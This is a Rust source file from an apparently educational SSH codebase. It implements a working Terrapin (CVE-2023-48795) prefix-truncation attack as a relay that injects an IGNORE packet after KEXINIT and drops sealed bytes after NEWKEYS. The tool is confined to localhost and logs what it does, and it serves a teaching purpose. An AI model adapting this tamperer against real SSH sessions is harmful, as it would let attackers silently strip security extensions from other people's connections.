//! `conch terrapin`: Nikhil's tamperer for the handshake (chapter 16),
//! the attack Bäumer, Brinkmann and Schwenk published in December 2023
//! as Terrapin (CVE-2023-48795).
//!
//! It sits on the path like chapter 2's tap and passes every byte on,
//! with two changes in one direction (toward Kavya's laptop unless
//! `--toward L`):
//!
//!   1. right after the other side's KEXINIT, it writes one IGNORE of
//!      its own, 16 bytes in clear, so the receiver's count of packets
//!      runs one ahead of the sender's;
//!   2. after the sender's NEWKEYS, it drops the first `drop` sealed
//!      bytes: a whole sealed packet, whose size it knows from earlier
//!      days, so the counts agree again.
//!
//! A lab tool: it listens on 127.0.0.1 only, for one connection, and
//! prints what it did.

use crate::packet;
use crate::random::Random;
use crate::{msg, wire};
use std::io::{Read, Write};
use std::net::{Shutdown, TcpListener, TcpStream};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Instant;

/// What Nikhil does, and to which direction.
#[derive(Clone, Copy)]
pub struct Plan {
    /// true: to the packets going to Kavya's laptop (from the box).
    pub toward_client: bool,
    /// Write one IGNORE after the sender's KEXINIT.
    pub ignore: bool,
    /// Sealed bytes to drop after the sender's NEWKEYS.
    pub drop: usize,
}

/// RFC 4253 11.2: an IGNORE with an empty string: a 5-byte payload,
/// 16 bytes on the wire (4 + 1 + 5 + 6 of padding).
pub const IGNORE_PAYLOAD: [u8; 5] = [msg::IGNORE, 0, 0, 0, 0];

struct Shared {
    start: Instant,
    /// Bytes each side sent, and bytes delivered to the other:
    /// [K to L, L to K].
    sent: [usize; 2],
    delivered: [usize; 2],
    /// Packets numbered as Nikhil sees them, both ways together.
    rows: usize,
}

struct Side {
    from_client: bool,
    tamper: bool,
    plan: Plan,
    buf: Vec<u8>,
    version_done: bool,
    sealed: bool,
    /// Packets the receiver will count, from its KEXINIT on.
    counted: u32,
    inserted: bool,
    dropped: usize,
}

impl Side {
    fn dir(&self) -> &'static str {
        if self.from_client { "K to L" } else { "L to K" }
    }

    fn to_whom(&self) -> &'static str {
        if self.from_client { "L" } else { "K" }
    }

    /// Takes in what one read brought; returns what to pass on.
    fn feed(
        &mut self,
        data: &[u8],
        sh: &mut Shared,
        rng: &mut Random,
    ) -> Vec<u8> {
        let ms = sh.start.elapsed().as_millis();
        if self.sealed {
            return self.sealed_bytes(data, ms);
        }
        self.buf.extend_from_slice(data);
        let mut out = Vec::new();
        loop {
            if !self.version_done {
                let Some(i) = self.buf.iter().position(|&b| b == b'\n') else {
                    break;
                };
                let line: Vec<u8> = self.buf.drain(..=i).collect();
                let text =
                    String::from_utf8_lossy(&line).trim_end().to_string();
                self.version_done = text.starts_with("SSH-");
                self.row(sh, ms, line.len(), &format!("version line {text}"));
                out.extend_from_slice(&line);
                continue;
            }
            match packet::parse(&self.buf, 0) {
                Ok(Some((p, used))) => {
                    let bytes: Vec<u8> = self.buf.drain(..used).collect();
                    let t = p.msg_type();
                    let what = format!(
                        "{}, the receiver's packet {}",
                        msg::label(t),
                        self.counted
                    );
                    self.counted += 1;
                    self.row(sh, ms, used, &what);
                    out.extend_from_slice(&bytes);
                    if t == msg::KEXINIT && self.tamper && self.plan.ignore {
                        out.extend_from_slice(&self.ignore(sh, ms, rng));
                    }
                    // RFC 4253 7.3: everything after NEWKEYS is sealed.
                    if t == msg::NEWKEYS {
                        self.sealed = true;
                        let rest = std::mem::take(&mut self.buf);
                        let more = self.feed(&rest, sh, rng);
                        out.extend_from_slice(&more);
                        break;
                    }
                }
                Ok(None) => break,
                Err(_) => {
                    // not a plain packet: count the rest as sealed
                    self.sealed = true;
                    let rest = std::mem::take(&mut self.buf);
                    out.extend_from_slice(&self.feed(&rest, sh, rng));
                    break;
                }
            }
        }
        out
    }

    /// Nikhil's packet: an IGNORE the sender never sent.
    fn ignore(
        &mut self,
        sh: &mut Shared,
        ms: u128,
        rng: &mut Random,
    ) -> Vec<u8> {
        let wire = packet::build(&IGNORE_PAYLOAD, rng).expect("16 bytes");
        self.inserted = true;
        let what = format!(
            "{}, written by Nikhil: the receiver's packet {}",
            msg::label(msg::IGNORE),
            self.counted
        );
        self.counted += 1;
        sh.rows += 1;
        println!(
            "Nikhil added: packet {}, +{ms} ms, {}, {} bytes, {what}",
            sh.rows,
            self.dir(),
            wire.len()
        );
        println!("    {}", wire::hex(&wire));
        wire
    }

    /// After NEWKEYS: drop the first `plan.drop` bytes, pass the rest.
    fn sealed_bytes(&mut self, data: &[u8], ms: u128) -> Vec<u8> {
        let want = if self.tamper { self.plan.drop } else { 0 };
        let k = want.saturating_sub(self.dropped).min(data.len());
        if k > 0 {
            self.dropped += k;
            println!(
                "Nikhil dropped: +{ms} ms, {}, {k} sealed bytes, never passed \
                 on to {}",
                self.dir(),
                self.to_whom()
            );
            for line in data[..k].chunks(16).take(2) {
                println!("    {}", wire::hex(line));
            }
            if self.dropped == want {
                println!(
                    "Nikhil dropped: {want} sealed bytes in all, {}",
                    self.dir()
                );
            }
        }
        let rest = &data[k..];
        if !rest.is_empty() {
            println!(
                "Nikhil saw: +{ms} ms, {}, {} sealed bytes, passed on",
                self.dir(),
                rest.len()
            );
        }
        rest.to_vec()
    }

    fn row(&self, sh: &mut Shared, ms: u128, bytes: usize, what: &str) {
        sh.rows += 1;
        println!(
            "Nikhil saw: packet {}, +{ms} ms, {}, {bytes} bytes, {what}",
            sh.rows,
            self.dir()
        );
    }
}

fn pump(
    mut from: TcpStream,
    mut to: TcpStream,
    mut side: Side,
    sh: Arc<Mutex<Shared>>,
    mut rng: Random,
) {
    let mut buf = [0u8; 65536];
    loop {
        let n = match from.read(&mut buf) {
            Ok(0) | Err(_) => break,
            Ok(n) => n,
        };
        let out = {
            let mut s = sh.lock().unwrap();
            let d = !side.from_client as usize;
            let out = side.feed(&buf[..n], &mut s, &mut rng);
            s.sent[d] += n;
            s.delivered[d] += out.len();
            out
        };
        if !out.is_empty() && to.write_all(&out).is_err() {
            break;
        }
    }
    let _ = to.shutdown(Shutdown::Write);
}

/// Listens on 127.0.0.1:`listen`, relays one connection to
/// 127.0.0.1:`target` with the plan's two changes, then prints what
/// each side sent and what the other received.
pub fn run(listen: u16, target: u16, plan: Plan) -> Result<(), String> {
    let l = TcpListener::bind(("127.0.0.1", listen))
        .map_err(|e| format!("listen on 127.0.0.1:{listen}: {e}"))?;
    let who = if plan.toward_client { "K" } else { "L" };
    println!(
        "terrapin: Nikhil's shop, 127.0.0.1:{listen} to 127.0.0.1:{target}, \
         one connection; toward {who}: {}one IGNORE after the KEXINIT, \
         then drop {} sealed bytes",
        if plan.ignore { "" } else { "no " },
        plan.drop
    );
    let (client, _) = l.accept().map_err(|e| e.to_string())?;
    let server = TcpStream::connect(("127.0.0.1", target))
        .map_err(|e| format!("connect to 127.0.0.1:{target}: {e}"))?;
    let sh = Arc::new(Mutex::new(Shared {
        start: Instant::now(),
        sent: [0, 0],
        delivered: [0, 0],
        rows: 0,
    }));
    let side = |from_client: bool| Side {
        from_client,
        tamper: from_client != plan.toward_client,
        plan,
        buf: Vec::new(),
        version_done: false,
        sealed: false,
        counted: 0,
        inserted: false,
        dropped: 0,
    };
    let rng = || Random::from_env().map_err(|e| e.to_string());
    let clone = |s: &TcpStream| s.try_clone().map_err(|e| e.to_string());
    let (c2, s2) = (clone(&client)?, clone(&server)?);
    let up = {
        let (sh, r, sd) = (sh.clone(), rng()?, side(true));
        thread::spawn(move || pump(client, server, sd, sh, r))
    };
    let down = {
        let (sh, r, sd) = (sh.clone(), rng()?, side(false));
        thread::spawn(move || pump(s2, c2, sd, sh, r))
    };
    let _ = up.join();
    let _ = down.join();
    let s = sh.lock().unwrap();
    println!();
    for (d, (from, to)) in [("K", "L"), ("L", "K")].iter().enumerate() {
        let diff = s.delivered[d] as i64 - s.sent[d] as i64;
        println!(
            "{from} sent {} bytes; {to} received {} ({diff:+})",
            s.sent[d], s.delivered[d]
        );
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn terrapin_ignore_is_16_bytes() {
        let mut rng = Random::seeded(16);
        let w = packet::build(&IGNORE_PAYLOAD, &mut rng).unwrap();
        // 4 + 1 + 5 = 10; padding 6 makes 16, a multiple of 8
        assert_eq!(w.len(), 16);
        assert_eq!(&w[..6], &[0, 0, 0, 12, 6, msg::IGNORE]);
    }
}
